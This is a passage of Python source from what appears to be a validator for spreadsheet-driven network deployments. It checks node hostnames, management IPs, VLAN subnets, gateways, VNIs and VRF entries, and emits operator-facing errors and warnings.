        # R4-13: warn on hidden rows. openpyxl preserves the row.hidden
        # flag; the parser ignores it and processes the row as if visible.
        # Operators hide rows to "remove" a host from the deploy; they get
        # it deployed anyway.
        rd = ws.row_dimensions.get(row)
        if rd is not None and rd.hidden:
            result.warn("Nodes",
                        f"Row {row} is hidden in Excel but has data — the "
                        f"parser will process it as if visible. To exclude "
                        f"a host, set Enabled=No (don't just hide the row).")

        node_count += 1
        func_str = str(func).strip()
        # N8: warn if Name is blank — the parser silently coerces hostname
        # to Function value, which can collide with other rows.
        raw_name = _cell(ws, row, name_col)
        if raw_name is None or not str(raw_name).strip():
            result.warn("Nodes",
                        f"Row {row}: Name is blank — parser will use "
                        f"Function value ('{func_str}') as hostname. "
                        f"Explicit Name avoids silent collisions.")
        name_str = str(raw_name or func_str).strip()

        # ERA-45: warn when the Name prefix implies a different role than the
        # Function. The Function stays AUTHORITATIVE (the parser trusts it) —
        # this only flags a likely-mislabeled row so the operator can check it.
        # Root-caused on an 8SU partner submission: gs-plane1-* (GPU spine) rows carried
        # Function gl-plane1 (GPU leaf), so the switches rendered as leaves and
        # were left unprovisioned. The cl/csl pair is exempt — the hostname
        # fallback can't distinguish a converged csl-/cl- name from the
        # dedicated 'cl' Function.
        _name_role = canonical_category('', name_str)
        _func_role = canonical_category(func_str, None)
        if (_name_role and _func_role and _name_role != _func_role
                and {_name_role, _func_role} != {'cl', 'csl'}):
            result.warn(
                "Nodes",
                f"Row {row}: {name_str} has Function '{func_str}' (role "
                f"{_func_role}) but its name implies role {_name_role}. The "
                f"Function is authoritative — if the name is correct, fix the "
                f"Function. A mislabeled spine/leaf or wrong plane leaves the "
                f"switch unprovisioned.")

        # T3/T4: reserved hostname collision. These names are sentinels
        # used by the topology generator (air-oob-switch is auto-injected
        # as the Air OOB bridge; outbound marks internet-link rows). A
        # user node with the same name silently overwrites / collides.
        # Exception: Enabled=Air documentary rows EXPECT these names —
        # they document the auto-injected infra rather than colliding
        # with it (validated separately above against _KNOWN_AIR_NODES).
        _RESERVED_NAMES = {'air-oob-switch', 'outbound', 'dhcp-oob',
                            'oob-server-01', 'dhcp-edge'}
        # Look ahead one cell to find the Enabled value early; the full
        # is_enabled / is_air_documentary computation happens below but
        # we need to suppress the reserved-names error here.
        _enabled_lookahead = (
            str(_cell(ws, row, enabled_col) or '').strip().lower()
            if enabled_col else ''
        )
        if name_str.lower() in _RESERVED_NAMES and _enabled_lookahead != 'air':
            result.error("Nodes",
                         f"Row {row}: Name '{name_str}' is reserved for "
                         f"Air-injected infrastructure. Either rename the "
                         f"row, or mark Enabled=Air to document the "
                         f"auto-injected entity rather than colliding "
                         f"with it.")

        # T11/T12: RFC1123 hostname format. Parser silently drops
        # invalid hostnames from topology JSON.
        if name_str:
            # R4-12: detect Unicode lookalikes / zero-width / emoji before
            # the generic message, since those look identical to plain
            # ASCII in the spreadsheet editor.
            invisible = {ch for ch in name_str if ord(ch) < 32 or ord(ch) == 127
                          or (0x200B <= ord(ch) <= 0x200F)
                          or ord(ch) == 0xFEFF}
            non_ascii = [ch for ch in name_str if ord(ch) > 127]
            if invisible:
                result.error("Nodes",
                             f"Row {row}: Name '{name_str}' contains invisible "
                             f"characters (codepoints "
                             f"{', '.join(f'U+{ord(c):04X}' for c in sorted(invisible))}). "
                             f"Likely pasted from a document; retype the name.")
            elif non_ascii:
                result.error("Nodes",
                             f"Row {row}: Name '{name_str}' contains non-ASCII "
                             f"characters ({''.join(non_ascii[:5])}). "
                             f"Hostnames must be ASCII letters/digits/hyphens "
                             f"(RFC1123); Cumulus, dnsmasq, and SSH all reject "
                             f"non-ASCII hostnames.")
            elif re.search(r'[^a-zA-Z0-9\-]', name_str):
                result.error("Nodes",
                             f"Row {row}: Name '{name_str}' contains invalid "
                             f"characters. Hostnames must be letters/digits/"
                             f"hyphens only (RFC1123). Spaces, slashes, dots, "
                             f"underscores all break topology generation.")
            elif name_str.isdigit():
                result.error("Nodes",
                             f"Row {row}: Name '{name_str}' is all-digit. "
                             f"RFC1123 requires at least one letter in a "
                             f"hostname label.")
            elif name_str.startswith('-') or name_str.endswith('-'):
                result.error("Nodes",
                             f"Row {row}: Name '{name_str}' starts or ends "
                             f"with a hyphen. RFC1123 disallows hyphens at "
                             f"label boundaries.")
            elif len(name_str) > 63:
                result.error("Nodes",
                             f"Row {row}: Name '{name_str}' exceeds 63 "
                             f"characters (RFC1123 max label length).")

        # Resolve to canonical category — accepts both canonical role
        # strings and legacy hostname-as-role values.
        category = canonical_category(func_str, name_str)
        is_switch_node = category in _SWITCH_CATEGORIES

        # Either core (collapsed) or csl (dedicated_gpu) satisfies the
        # "have at least one converged-fabric leaf" check.
        if category in _CONVERGED_LEAF_CATEGORIES:
            has_core = True

        # Step 3: per-arch role allow-list enforcement (docs/ROLES.md).
        # Accumulate hits; emit one rolled-up message per arch at the end.
        if func_str.lower() not in CANONICAL_ROLES:
            non_canonical_funcs.append((row, func_str))

        # Track for duplicate detection — Name must be unique per row;
        # Function may legitimately repeat when canonical roles are used.
        functions_seen.append((func_str, row))
        names_seen.append((name_str, row))

        # Enabled column is optional; default to enabled when missing/blank.
        # Allowed values: Yes / True / 1 / blank → enabled
        #                 No / False / 0         → disabled (skip provisioning)
        #                 Air                    → documentary (skip provisioning,
        #                                          row exists for operator awareness
        #                                          of auto-injected Air infra)
        enabled_val = _cell(ws, row, enabled_col) if enabled_col else None
        enabled_str = ('yes' if enabled_val is None or enabled_val == ''
                       else str(enabled_val).strip().lower())
        is_air_documentary = (enabled_str == 'air')
        is_enabled = enabled_str in ('yes', 'true', '1', '')
        if enabled_str not in _ENABLED_VALUES:
            result.error("Nodes",
                         f"{result.at('Nodes', row, enabled_col)}: Enabled "
                         f"{enabled_val!r} for {name_str} is not Yes, No or "
                         f"Air (True/False/1/0 and blank = Yes are also "
                         f"accepted). The generator would drop the node "
                         f"without saying so.")

        # Type column rules (only when present in the sheet)
        type_val = ''
        if type_col:
            type_raw = _cell(ws, row, type_col)
            type_val = str(type_raw or '').strip().lower() if type_raw else ''
            # T1: Type value must be in the allowed set when populated
            if type_val and type_val not in _VALID_TYPES:
                result.error(
                    "Nodes",
                    f"Row {row} ({name_str}): Type '{type_val}' is not "
                    f"valid. Allowed: {sorted(_VALID_TYPES)}.")
                type_val = ''  # treat as missing for downstream checks

        if is_air_documentary:
            # T2: Enabled=Air rows must reference a known Air-only node.
            # This runs whether or not the Type column is present — a real
            # node typo'd (or copied) as Enabled=Air must not silently drop
            # out of provisioning on legacy (Type-less) Excels.
            expected_type = _KNOWN_AIR_NODES.get(name_str.lower())
            if expected_type is None and _CUST_NET_EDGE_RE.match(name_str.lower()):
                expected_type = 'switch'
            if expected_type is None:
                result.error(
                    "Nodes",
                    f"Row {row}: Enabled=Air but Name '{name_str}' is "
                    f"not a known Air-only node. Either rename the row "
                    f"or set Enabled=Yes/No. Known Air-only nodes: "
                    f"{', '.join(sorted(_KNOWN_AIR_NODES))}.")
            # T3: Air row's Type must match the known class (only checkable
            # when a Type was supplied).
            elif type_val and type_val != expected_type:
                result.error(
                    "Nodes",
                    f"Row {row}: Air-only node '{name_str}' is a "
                    f"{expected_type}, but Type='{type_val}'. Air "
                    f"auto-injects it as a {expected_type}; the row "
                    f"should match.")
        elif type_col:
            # T4: Function/Type consistency for Enabled=Yes/No rows
            # (only meaningful when a Type column exists).
            func_lower = func_str.lower()
            if type_val == 'switch' and func_lower in _NODE_FUNCTIONS:
                result.error(
                    "Nodes",
                    f"Row {row} ({name_str}): Function '{func_str}' is a "
                    f"server/node role but Type='switch'. Change Type "
                    f"to 'node' or pick a switch Function.")
            elif type_val == 'node' and func_lower in _SWITCH_FUNCTIONS:
                result.error(
                    "Nodes",
                    f"Row {row} ({name_str}): Function '{func_str}' is a "
                    f"switch role but Type='node'. Change Type to "
                    f"'switch' or pick a server/node Function.")

        # Arch-restricted Function values. A canonical role can still be
        # meaningless on the wrong arch (e.g. `csl` only exists in
        # dual-plane; `ext-storage` only has CSL templates emitting BGP
        # toward it). Catch these so operators don't silently misconfig.
        # Skip for Enabled=Air documentary rows — those are auto-injected
        # infra and may carry reserved roles regardless of arch (e.g.
        # cust-net-edge documentary with Function=edge on every arch).
        if (arch
                and not is_air_documentary
                and func_str.lower() in ARCH_RESTRICTED_FUNCTIONS
                and arch not in ARCH_RESTRICTED_FUNCTIONS[func_str.lower()]):
            valid_archs = sorted(ARCH_RESTRICTED_FUNCTIONS[func_str.lower()])
            result.error(
                "Nodes",
                f"Row {row} ({name_str}): Function '{func_str}' is only "
                f"valid on arch(s) {valid_archs}; current arch is '{arch}'. "
                f"Switch templates for '{arch}' don't peer with this role — "
                f"the deploy would silently leave it inert."
            )

        node_data = {'function': func_str, 'name': name_str, 'row': row,
                     'ip_col': ip_col, 'ip': None, 'prefix': None, 'gateway': None,
                     'enabled': is_enabled,
                     'is_air_documentary': is_air_documentary,
                     'oob_vlan': '', 'oob_svi': None}

        # OOB VLAN — mirrors excel_parser.py's parse_nodes: normalise to a
        # bare id string ('201'), tolerating floats from Excel (201.0).
        # Feeds resolve_oob_vlans() for the cross-sheet OOB VLAN guardrails.
        if oob_vlan_col:
            oob_vlan_raw = _cell(ws, row, oob_vlan_col)
            if oob_vlan_raw is None or str(oob_vlan_raw).strip() == '':
                node_data['oob_vlan'] = ''
            elif isinstance(oob_vlan_raw, float) and oob_vlan_raw.is_integer():
                node_data['oob_vlan'] = str(int(oob_vlan_raw))
            else:
                node_data['oob_vlan'] = str(oob_vlan_raw).strip()

        oob_svi = _cell(ws, row, oob_svi_col)
        if oob_svi is not None and str(oob_svi).strip():
            oob_svi = str(oob_svi).strip()
            if canonical_category(func_str, name_str) != 'oob-switch':
                result.warn(
                    "Nodes",
                    f"{result.at('Nodes', row, oob_svi_col)}: OOB in is only "
                    f"used on oob-switch rows; ignored.")
            else:
                node_data['oob_svi'] = oob_svi
                node_data['oob_svi_ref'] = result.at('Nodes', row, oob_svi_col)

        # Mgmt IP — optional for switches in Air deployments (auto-assigned).
        # Also optional for ext-storage (customer-side simulated aggregate;
        # has no OOB cabling, Mgmt IP not meaningful — see canonical role)
        # and for any Enabled=Air documentary row (auto-injected infra).
        # Use raw cell access for the whitespace check; _cell() strips.
        ip_raw_cell = ws.cell(row=row, column=ip_col).value
        ip = _cell(ws, row, ip_col)
        if ip is None or str(ip).strip() == '':
            is_ext_storage = canonical_category(func_str, name_str) == 'ext-storage'
            if (not (deploy_in_air and is_switch_node)
                    and not is_ext_storage
                    and not is_air_documentary):
                result.error("Nodes", f"Row {row} ({func_str}): Missing management IP")
        else:
            ip_str = str(ip).strip()
            # N4: warn if surrounding whitespace in the raw cell; parser
            # writes raw value downstream so dnsmasq lines and ansible_host
            # get malformed.
            if isinstance(ip_raw_cell, str) and ip_raw_cell != ip_str:
                result.warn("Nodes",
                            f"Row {row} ({func_str}): Mgmt IP cell has leading/"
                            f"trailing whitespace ({ip_raw_cell!r}); the parser "
                            f"writes the raw value to dnsmasq + ansible_host, "
                            f"which will be malformed.")
            if not _is_valid_ip(ip_str):
                # R4-14: hint when operator put CIDR in the IP column — the
                # mgmt-IP column is the host part only; prefix goes in the
                # Prefix column.
                hint = ""
                if '/' in ip_str and _is_valid_cidr(ip_str):
                    host_part = ip_str.split('/')[0]
                    prefix_part = ip_str.split('/')[1]
                    hint = (f" Put '{host_part}' in the Mgmt IP column and "
                            f"'/{prefix_part}' in the Prefix column.")
                result.error("Nodes", f"Row {row} ({func_str}): Invalid IP address: '{ip_str}'.{hint}")
            elif ip_str in ('0.0.0.0', '255.255.255.255') or ip_str.startswith('127.'):
                # N3: reserved addresses produce broken NVUE + ansible_host
                result.error("Nodes",
                             f"Row {row} ({func_str}): Mgmt IP '{ip_str}' is a "
                             f"reserved address (0.0.0.0, 127.x.y.z, or broadcast); "
                             f"produces broken DHCP reservations and ansible_host SSH.")
            else:
                ips_seen.append((ip_str, row, func_str))
                node_data['ip'] = ip_str

        # Prefix — N5: /0 is invalid (whole IPv4 space); ranges 1-32 only.
        prefix = _cell(ws, row, prefix_col)
        if prefix is not None:
            try:
                p = int(prefix)
                if p < 1 or p > 32:
                    result.error("Nodes",
                                 f"Row {row} ({func_str}): Prefix out of range: {p} "
                                 f"(must be 1-32; /0 covers the whole IPv4 space "
                                 f"and is silently dropped from generated config).")
                else:
                    node_data['prefix'] = p
            except (TypeError, ValueError):
                result.error("Nodes", f"Row {row} ({func_str}): Invalid prefix: '{prefix}'")

        # Gateway
        gw = _cell(ws, row, gateway_col)
        if gw is not None and str(gw).strip():
            gw_str = str(gw).strip()
            if not _is_valid_ip(gw_str):
                result.error("Nodes", f"Row {row} ({func_str}): Invalid gateway: '{gw}'")
            else:
                node_data['gateway'] = gw_str

        # Gateway within node's own subnet
        # This is a warning, not an error — in ERA multi-subnet mgmt designs,
        # the OOB server on the first subnet acts as a router, so nodes on
        # other subnets may legitimately use a gateway from a different subnet.
        if node_data['ip'] and node_data['prefix'] and node_data['gateway']:
            try:
                node_net = ipaddress.IPv4Network(
                    f"{node_data['ip']}/{node_data['prefix']}", strict=False)
                gw_addr = ipaddress.IPv4Address(node_data['gateway'])
                if gw_addr not in node_net:
                    result.warn("Nodes",
                                f"Row {row} ({func_str}): Gateway {node_data['gateway']} "
                                f"is outside node subnet {node_net}")
            except ValueError:
                pass  # Already reported above

        # MAC
        mac = _cell(ws, row, mac_col)
        if mac is not None and str(mac).strip():
            if not MAC_RE.match(str(mac).strip()):
                result.error("Nodes", f"Row {row} ({func_str}): Invalid MAC format: '{mac}'")

        parsed_nodes.append(node_data)

    # Step 3 rollup: one message summarising every non-canonical Function
    # cell, with severity per ROLE_ENFORCEMENT for this arch.
    if non_canonical_funcs:
        rows_str = ', '.join(str(r) for r, _ in non_canonical_funcs[:8])
        if len(non_canonical_funcs) > 8:
            rows_str += f', ... ({len(non_canonical_funcs)} total)'
        distinct_examples = sorted({v for _, v in non_canonical_funcs})[:6]
        msg = (f"{len(non_canonical_funcs)} Function cell(s) hold non-canonical "
               f"role values (see docs/ROLES.md). Rows: {rows_str}. "
               f"Examples: {distinct_examples}.")
        if enforcement == 'strict':
            result.error("Nodes", msg)
        else:
            result.warn("Nodes", msg)

    # Must have at least the converged-fabric leaf pair
    # (core/core for collapsed designs; csl/csl for dedicated_gpu).
    if not has_core:
        result.error("Nodes", "No converged-fabric leaf switches found (need at least core or csl in Function column)")

    # Check node count
    if node_count == 0:
        result.error("Nodes", "No nodes found — sheet appears empty")

    # Duplicate Name — every row must have a unique hostname. When Function
    # is canonical, multiple rows legitimately share the same Function value
    # (e.g. two csl rows both with Function='csl'), so uniqueness moves to
    # the Name column. Legacy hostname-as-role inputs continue to detect
    # collisions here because Name typically equals Function.
    name_counts = Counter(n for n, _ in names_seen)
    for n, count in name_counts.items():
        if count > 1:
            rows = [r for nn, r in names_seen if nn == n]
            result.error("Nodes", f"Duplicate Name '{n}' on rows: {rows}")

    # Duplicate Function: only flagged for non-canonical values (canonical
    # repeats are expected post-step-4; hostname-as-role repeats indicate
    # the operator pasted the same hostname twice).
    func_counts = Counter(f for f, _ in functions_seen)
    for func_name, count in func_counts.items():
        if count > 1 and func_name.lower() not in CANONICAL_ROLES:
            rows = [r for f, r in functions_seen if f == func_name]
            result.error("Nodes", f"Duplicate function name '{func_name}' on rows: {rows}")

    # Duplicate IPs
    ip_counts = Counter(ip for ip, _, _ in ips_seen)
    for ip_addr, count in ip_counts.items():
        if count > 1:
            entries = ", ".join(f"{result.at('Nodes', r, ip_col)} ({f})"
                                for ip, r, f in ips_seen if ip == ip_addr)
            result.error("Nodes", f"Duplicate management IP '{ip_addr}' used by: {entries}")

    return parsed_nodes


def validate_vlans(ws, result):
    """Validate VLANs & Profiles sheet: VLAN section integrity.

    Returns a list of parsed VLAN dicts for cross-validation:
        [{'id': int, 'name': str, 'subnet': str, 'gateway': str, 'network': IPv4Network, 'row': int}, ...]
    """
    # Check header row
    header_row2 = _cell(ws, 2, 1)
    if header_row2 != 'VLAN ID':
        result.warn("VLANs & Profiles", f"Expected 'VLAN ID' header in row 2 col 1, got: '{header_row2}'")

    # Dynamic column lookup for optional columns (DHCP Relay Client lives
    # past the fixed positions and is read by name from the header).
    # Multi-line headers permitted (operator help text on second line).
    header_cols = {}
    for c in range(1, ws.max_column + 1):
        h = _cell(ws, 2, c)
        if h:
            first_line = str(h).splitlines()[0].strip()
            header_cols[first_line.lower().replace(' ', '_')] = c
    dhcp_relay_client_col = header_cols.get('dhcp_relay_client')

    vlan_ids = []
    vlan_names = []
    parsed_vlans = []

    # Parse VLAN rows (start row 3, end when col 1 is empty or non-integer)
    for row in range(3, ws.max_row + 1):
        vlan_id = _cell(ws, row, 1)
        if vlan_id is None:
            break
        # Strict type check: the parser only treats integer cells as
        # VLAN rows. Text-typed cells (`"900"`) or float-typed cells
        # (`900.5`) get silently dropped from the inventory. Fail loudly
        # so operators don't get their VLAN deleted without warning.
        if isinstance(vlan_id, bool):
            # `bool` is technically `int`-typed in Python; reject up front
            result.error("VLANs & Profiles",
                         f"{result.at('VLANs & Profiles', row, 1)}: VLAN ID "
                         f"is a boolean ({vlan_id}). "
                         f"Use an integer between 1 and 4094.")
            continue
        if not isinstance(vlan_id, int):
            # Distinguish text-typed cell (silently dropped by parser)
            # from a non-VLAN section row (intentional end-of-section).
            vlan_id_str = str(vlan_id).strip()
            if vlan_id_str and vlan_id_str.lower() not in (
                    'vrfs', 'port profiles', 'dhcp relay', 'vlan id'):
                # Looks like an intended VLAN ID but the wrong type
                try:
                    coerced = int(vlan_id_str)
                    result.error("VLANs & Profiles",
                                 f"{result.at('VLANs & Profiles', row, 1)}: "
                                 f"VLAN ID '{vlan_id}' is text-"
                                 f"typed (Excel column format = Text). Parser "
                                 f"requires integer-typed cells; this row would "
                                 f"be silently dropped. Re-enter as an integer "
                                 f"({coerced}) or change the cell format to Number.")
                except ValueError:
                    pass  # genuinely not a VLAN ID; let the break fire
            break  # Hit the VRFs section or something else

        name = _cell(ws, row, 2)
        subnet = _cell(ws, row, 4)
        gateway = _cell(ws, row, 5)
        vrf = _cell(ws, row, 6)

        vlan_ids.append((vlan_id, row))
        vlan_data = {'id': vlan_id, 'name': str(name).strip() if name else '',
                     'subnet': None, 'gateway': None, 'network': None,
                     'vrf': str(vrf).strip() if vrf else '',
                     'dhcp_relay_client': '',
                     'row': row}

        if dhcp_relay_client_col:
            raw_client = _cell(ws, row, dhcp_relay_client_col)
            vlan_data['dhcp_relay_client'] = str(raw_client).strip() if raw_client else ''

        if name:
            vlan_names.append((str(name).strip(), row))

        # VLAN ID range
        if vlan_id < 1 or vlan_id > 4094:
            result.error("VLANs & Profiles",
                         f"{result.at('VLANs & Profiles', row, 1)}: VLAN ID "
                         f"{vlan_id} out of valid range (1-4094)")

        # Subnet
        if subnet and str(subnet).strip():
            subnet_str = str(subnet).strip()
            if not _is_valid_cidr(subnet_str):
                result.error("VLANs & Profiles", f"Row {row} (VLAN {vlan_id}): Invalid subnet: '{subnet}'")
            else:
                vlan_data['subnet'] = subnet_str
                try:
                    vlan_data['network'] = ipaddress.IPv4Network(subnet_str, strict=False)
                    # R3-15: subnet prefix sanity. /0-/15 is way too broad
                    # (operator typo — switch will originate huge ranges into
                    # BGP). /31-/32 is too narrow for an SVI with VRR.
                    prefix = vlan_data['network'].prefixlen
                    if prefix < 16:
                        result.error("VLANs & Profiles",
                                     f"Row {row} (VLAN {vlan_id}): subnet "
                                     f"{subnet_str} has prefix /{prefix} which "
                                     f"is too broad ({vlan_data['network'].num_addresses} "
                                     f"addresses). Likely a typo. Switches "
                                     f"will originate this into BGP, "
                                     f"blackholing routes.")
                    elif prefix >= 31:
                        # R3-14: /31 and /32 SVIs are problematic with VRR.
                        # /31 has 2 addresses (no broadcast/network), can't
                        # fit a VRR anycast gateway + per-switch IPs.
                        result.error("VLANs & Profiles",
                                     f"Row {row} (VLAN {vlan_id}): subnet "
                                     f"{subnet_str} has prefix /{prefix} which "
                                     f"can't fit a VRR anycast gateway plus "
                                     f"per-switch SVI IPs. Use /24-/30.")
                except ValueError:
                    pass
        else:
            result.warn("VLANs & Profiles", f"Row {row} (VLAN {vlan_id}): No subnet defined")

        # Gateway
        if gateway and str(gateway).strip():
            gw_str = str(gateway).strip()
            if not _is_valid_ip(gw_str):
                result.error("VLANs & Profiles", f"Row {row} (VLAN {vlan_id}): Invalid gateway: '{gw_str}'")
            else:
                vlan_data['gateway'] = gw_str

        # Gateway within VLAN subnet
        if vlan_data['network'] and vlan_data['gateway']:
            gw_addr = ipaddress.IPv4Address(vlan_data['gateway'])
            net = vlan_data['network']
            if gw_addr not in vlan_data['network']:
                result.error("VLANs & Profiles",
                             f"Row {row} (VLAN {vlan_id}): Gateway {vlan_data['gateway']} "
                             f"is outside VLAN subnet {vlan_data['network']}")
            elif net.prefixlen <= 30 and gw_addr in (net.network_address,
                                                     net.broadcast_address):
                which = "network" if gw_addr == net.network_address else "broadcast"
                result.error("VLANs & Profiles",
                             f"Row {row} (VLAN {vlan_id}): Gateway {gw_addr} is the "
                             f"{which} address of {net}; generate would make it the "
                             f"VRR anycast gateway. Use a host address such as "
                             f"{net.network_address + 1}.")

        parsed_vlans.append(vlan_data)

    if not vlan_ids:
        result.error("VLANs & Profiles", "No VLANs found")

    # Duplicate VLAN IDs — allowed when all duplicates are plane-suffixed
    # names (e.g. gpu_plane1 + gpu_plane2 sharing VLAN 900). Planes are
    # physically separate L2 broadcast domains, so reusing the tag is fine.
    row_to_name = {row: name for name, row in vlan_names}
    plane_pat = re.compile(r'^.+_plane\d+$', re.IGNORECASE)
    id_counts = Counter(vid for vid, _ in vlan_ids)
    for vid, count in id_counts.items():
        if count > 1:
            rows = [r for v, r in vlan_ids if v == vid]
            names = [row_to_name.get(r, '') for r in rows]
            if (all(plane_pat.match(n or '') for n in names)
                    and len(set(names)) == count):
                continue  # per-plane duplicate — legitimate
            result.error("VLANs & Profiles", f"Duplicate VLAN ID {vid} on rows: {rows}")

    # Duplicate VLAN names
    name_counts = Counter(n.lower() for n, _ in vlan_names)
    for name, count in name_counts.items():
        if count > 1:
            rows = [r for n, r in vlan_names if n.lower() == name]
            result.error("VLANs & Profiles", f"Duplicate VLAN name '{name}' on rows: {rows}")

    # Overlapping subnets
    nets = [(v['id'], v['network'], v['row']) for v in parsed_vlans if v['network']]
    for i in range(len(nets)):
        for j in range(i + 1, len(nets)):
            vid_a, net_a, row_a = nets[i]
            vid_b, net_b, row_b = nets[j]
            if net_a.overlaps(net_b):
                result.error("VLANs & Profiles",
                             f"Overlapping subnets: VLAN {vid_a} ({net_a}, row {row_a}) "
                             f"overlaps with VLAN {vid_b} ({net_b}, row {row_b})")

    # Subnet host bits — strict=False normalizes typos silently. Re-check
    # with strict=True and warn if the operator's input differs from the
    # canonical network address.
    for vlan_id, row, vlan_data in [(v['id'], v['row'], v) for v in parsed_vlans]:
        if not vlan_data.get('subnet') or not vlan_data.get('network'):
            continue
        original = vlan_data['subnet']
        try:
            ipaddress.IPv4Network(original, strict=True)
        except ValueError:
            result.error("VLANs & Profiles",
                         f"Row {row} (VLAN {vlan_id}): subnet '{original}' has "
                         f"host bits set (e.g. typo: should be a network address "
                         f"like '192.168.1.0/24', not '192.168.1.5/24'). The "
                         f"parser silently strips host bits, hiding typos.")

    # VNI uniqueness — duplicate VNIs cause bridge collisions at apply time,
    # EXCEPT across plane-suffixed VLANs (e.g. gpu_plane1 + gpu_plane2 sharing
    # one VNI on VLAN 900). Rail-optimized GPU planes own disjoint switch sets,
    # so the VLAN ID is locally significant to each and the shared VNI never
    # collides. Mirrors the duplicate-VLAN-ID plane exemption above.
    #
    # The shipped multi-plane models set vlan_plane_stride = 20 and
    # vni_plane_stride = 0, so planes get different VLAN IDs (plane 2 starts
    # 20 above plane 1) but share one VNI per GPU VLAN — this exemption is
    # load-bearing for them. Sharing matches the 2-8-9-800 OEM reference
    # configs, whose gsl-plane{1,2}-*.sh carry one VNI per GPU VLAN on every
    # leaf, and `vrf GPU evpn vni 289003` is shared across planes as well.
    _vni_plane_pat = re.compile(r'^.+_plane\d+$', re.IGNORECASE)
    # VXLAN VNI is a 24-bit field (RFC 7348): 1 .. 2**24 - 1. Out-of-range values
    # parse fine here but are rejected by NVUE at `nv config apply`, which is a
    # far worse place to discover a typo.
    _VNI_MAX = 2 ** 24 - 1
    vni_col = header_cols.get('vni')
    for v in parsed_vlans:
        # excel_parser's default for a blank VNI cell.
        v['vni'] = v['id'] + 4000
        v['vni_ref'] = f"the default VNI of VLAN {v['id']}"
    if vni_col:
        vni_seen = {}
        for v in parsed_vlans:
            vni_raw = _cell(ws, v['row'], vni_col)
            if vni_raw is None or (isinstance(vni_raw, str) and not vni_raw.strip()):
                continue
            ref = result.at('VLANs & Profiles', v['row'], vni_col)
            try:
                if isinstance(vni_raw, bool) or (
                        isinstance(vni_raw, float) and not vni_raw.is_integer()):
                    raise ValueError(vni_raw)
                vni = int(vni_raw)
            except (TypeError, ValueError):
                v['vni'] = None
                result.error("VLANs & Profiles",
                             f"{ref}: VNI {vni_raw!r} on VLAN {v['id']} is "
                             f"not a whole number. `make generate` stops with "
                             f"a traceback on it.")
                continue
            v['vni'] = vni
            v['vni_ref'] = ref
            if not 1 <= vni <= _VNI_MAX:
                result.error("VLANs & Profiles",
                             f"VNI {vni} on row {v['row']} is outside the valid "
                             f"VXLAN range 1-{_VNI_MAX} (24-bit, RFC 7348). "
                             f"NVUE rejects it at `nv config apply`.")
                continue
            is_plane = bool(_vni_plane_pat.match(v.get('name') or ''))
            if vni in vni_seen:
                other_row, other_plane = vni_seen[vni]
                if is_plane and other_plane:
                    continue  # isolated GPU planes may share a VNI
                result.error("VLANs & Profiles",
                             f"Duplicate VNI {vni} on rows {other_row} and "
                             f"{v['row']}. VNIs must be unique — overlapping "
                             f"VNIs cause bridge-domain collisions at apply time.")
            else:
                vni_seen[vni] = (v['row'], is_plane)

    # Required-VLAN gating: warn if any VLAN row is missing a subnet
    # (treated as error elsewhere via the SVI side, but the row itself
    # currently only warns — promote to error since dropping the SVI is
    # a silent failure).
    for v in parsed_vlans:
        if not v.get('subnet'):
            result.error("VLANs & Profiles",
                         f"Row {v['row']} (VLAN {v['id']}): subnet is required. "
                         f"Without a subnet, the generated config has no SVI "
                         f"for this VLAN (silent failure).")

    # R3-8: `gpu_plane_<N>` (underscore-digit) silently dropped by parser.
    # Operator likely meant `gpu_plane<N>` (no underscore). Warn.
    for v in parsed_vlans:
        name = (v.get('name') or '').strip().lower()
        m_bad = re.match(r'^gpu(_plane|_rail)_\d+', name)
        m_good_plane = re.match(r'^gpu_plane\d+$', name)
        m_good_rail = re.match(r'^gpu_rail\d+(_plane\d+)?$', name)
        if m_bad and not (m_good_plane or m_good_rail):
            # underscore between word and digit (e.g., `gpu_plane_1`)
            result.warn("VLANs & Profiles",
                        f"VLAN row {v['row']} '{v['name']}': name uses "
                        f"underscore-before-digit (e.g., `gpu_plane_1`); "
                        f"parser convention is `gpu_plane1` / `gpu_rail1` "
                        f"(no underscore between word and digit). This row "
                        f"is silently ignored by the parser.")

    return parsed_vlans


def validate_vrfs_section(ws, parsed_vlans, result):
    """Validate the VRFs section of VLANs & Profiles.

    Rules:
      - VRF Name must be unique (duplicates silently overwrite in parser)
      - L3 VNI must be a positive integer (text/0 crashes generate or
        silently drops the VRF block from generated config)
      - L3 VNI must not collide with any VLAN's VNI
      - the VRF's L3-VNI VLAN must be a VLAN 1-4094 that no tenant VLAN
        and no other VRF uses
    """
    # Find the VRFs section header
    vrfs_header_row = None
    for row in range(1, ws.max_row + 1):
        val = ws.cell(row=row, column=1).value
        if val and str(val).strip() == 'VRFs':
            vrfs_header_row = row
            break
    if vrfs_header_row is None:
        return  # no VRFs section; skip

    # Data rows start 2 after header (skip column-name row)
    vlan_col = 4
    for c in range(1, ws.max_column + 1):
        if str(ws.cell(vrfs_header_row + 1, c).value or '').strip().lower() == 'vlan':
            vlan_col = c
    tenant_vlans = {v['id']: v for v in parsed_vlans}
    vrf_vlans = {}
    seen_vrfs = {}
    vrf_l3_vnis = {}
    for row in range(vrfs_header_row + 2, ws.max_row + 1):
        name = ws.cell(row=row, column=1).value
        if name is None:
            continue
        name_str = str(name).strip()
        if not name_str or name_str in ('Port Profiles', 'DHCP Relay'):
            break  # end of section

        # Duplicate name?
        if name_str in seen_vrfs:
            result.error("VLANs & Profiles",
                         f"VRFs section row {row}: duplicate VRF name "
                         f"'{name_str}' (also on row {seen_vrfs[name_str]}). "
                         f"Parser silently overwrites the earlier definition; "
                         f"one of the two VRFs disappears from generated config.")
            continue
        seen_vrfs[name_str] = row

        _check_vrf_vlan(ws, row, vlan_col, name_str, tenant_vlans, vrf_vlans, result)

        # L3 VNI validity
        l3_vni_raw = ws.cell(row=row, column=3).value
        if l3_vni_raw is None or str(l3_vni_raw).strip() == '':
            result.error("VLANs & Profiles",
                         f"VRFs section row {row} ('{name_str}'): L3 VNI is "
                         f"blank. Generated config will be missing the "
                         f"`nv set vrf {name_str} evpn vni …` line.")
            continue
        if isinstance(l3_vni_raw, bool) or not isinstance(l3_vni_raw, int):
            try:
                l3_vni = int(str(l3_vni_raw).strip())
            except (TypeError, ValueError):
                result.error("VLANs & Profiles",
                             f"VRFs section row {row} ('{name_str}'): L3 VNI "
                             f"'{l3_vni_raw}' must be a positive integer. "
                             f"The parser will crash with a Python traceback "
                             f"at generate time.")
                continue
        else:
            l3_vni = l3_vni_raw
        if l3_vni <= 0:
            result.error("VLANs & Profiles",
                         f"VRFs section row {row} ('{name_str}'): L3 VNI "
                         f"must be positive (got {l3_vni}). Zero or negative "
                         f"values are silently dropped by the parser.")
            continue
